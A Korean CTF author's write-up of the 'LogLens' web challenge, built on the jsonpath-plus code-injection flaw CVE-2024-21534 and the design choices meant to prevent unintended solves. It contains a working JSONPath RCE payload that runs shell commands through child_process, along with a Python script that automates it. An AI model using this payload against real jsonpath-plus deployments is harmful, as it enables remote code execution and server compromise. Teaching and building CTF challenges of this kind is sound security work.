---
title: "[WEB] jsonpath-plus RCE (CVE-2024-21534) - LogLens"
date: 2026-12-09 10:05:00 +0900
category: Project
subcategory: SOTI CTF
tags: [Web, CTF, CVE, RCE, 출제]
---

SOTI CTF에 출제한 LogLens 문제입니다. 알려진 CVE를 식별해서 RCE까지 연결하는 화이트박스 문제로 냈습니다.

## 컨셉

사내 모니터링 도구 "LogLens". 보안 분석가가 이벤트 로그(JSON 배열)를 **JSONPath 식으로 직접 필터링**해서 검색하는 콘솔입니다. 입력한 JSONPath는 백엔드의 `jsonpath-plus`로 평가됩니다.

- 취약점: `jsonpath-plus` **CVE-2024-21534** (CWE-94, Code Injection / RCE, CVSS 9.8)
- 버전은 `9.0.0`으로 핀 고정 (10.2.0 미만이 취약)
- 목표: RCE로 서버의 `/flag.txt`를 읽기

`jsonpath-plus`의 `_eval`이 필터식 `[?(...)]`을 Node의 `vm` 모듈로 평가하는데, 샌드박싱이 제대로 안 돼서 필터식에 넣은 JS가 그대로 서버에서 실행됩니다. `constructor` 체인으로 `Function` 생성자 → `process` → `require('child_process')`에 도달하면 임의 명령 실행이 됩니다.

## 의도된 풀이

필터식의 반환값은 "이 항목을 통과시킬지"만 정하므로, 명령 출력을 회수하려고 **현재 항목 `@`에 결과를 심습니다.**

```
$[?(@.pwned = @.constructor.constructor("return process")()
    .mainModule.require("child_process").execSync("cat /flag.txt").toString())]
```

이 쿼리를 `q`로 보내면 응답 JSON의 각 항목에 `pwned` 필드로 `/flag.txt` 내용이 실려 나옵니다.

익스플로잇 자동화:

```python
import sys, json, urllib.parse, urllib.request

base = sys.argv[1].rstrip('/')
payload = (
    '$[?(@.pwned = @.constructor.constructor'
    '("return process")().mainModule.require("child_process")'
    '.execSync("cat /flag.txt").toString())]'
)
url = base + '/api/search?q=' + urllib.parse.quote(payload)
with urllib.request.urlopen(url, timeout=10) as r:
    data = json.load(r)

for item in data.get('result', []):
    if isinstance(item, dict) and 'pwned' in item:
        print('FLAG:', item['pwned'].strip())
        break
```

## 언인텐 방지로 신경 쓴 것

- FLAG는 소스/이미지에 없음. `entrypoint.sh`가 `FLAG` env를 `/flag.txt`로 떨구고 **env를 unset** → `process.env.FLAG`로는 못 얻고 반드시 파일 읽기/명령 실행을 거쳐야 함
- `/flag.txt`는 정적 서빙 범위(`public/`) 밖이라 HTTP로 직접 요청 불가
- 요청마다 `structuredClone(logs)` 복제본을 검색 대상으로 넘겨, 한 번 익스플로잇한 뒤 정상 쿼리에 FLAG가 남지 않음
- `jsonpath-plus`를 `9.0.0`으로 **정확히 핀 고정**(`^` 없음) + `npm ci` → 패치 버전이 끼어들어 풀이 불가가 되는 걸 방지
- 비권한 유저(`ctf`)로 실행 → RCE는 의도된 동작이지만 루팅/호스트 침범은 차단

## FLAG

형식은 `SOTI{...}`, whale 인스턴스별 주입입니다.
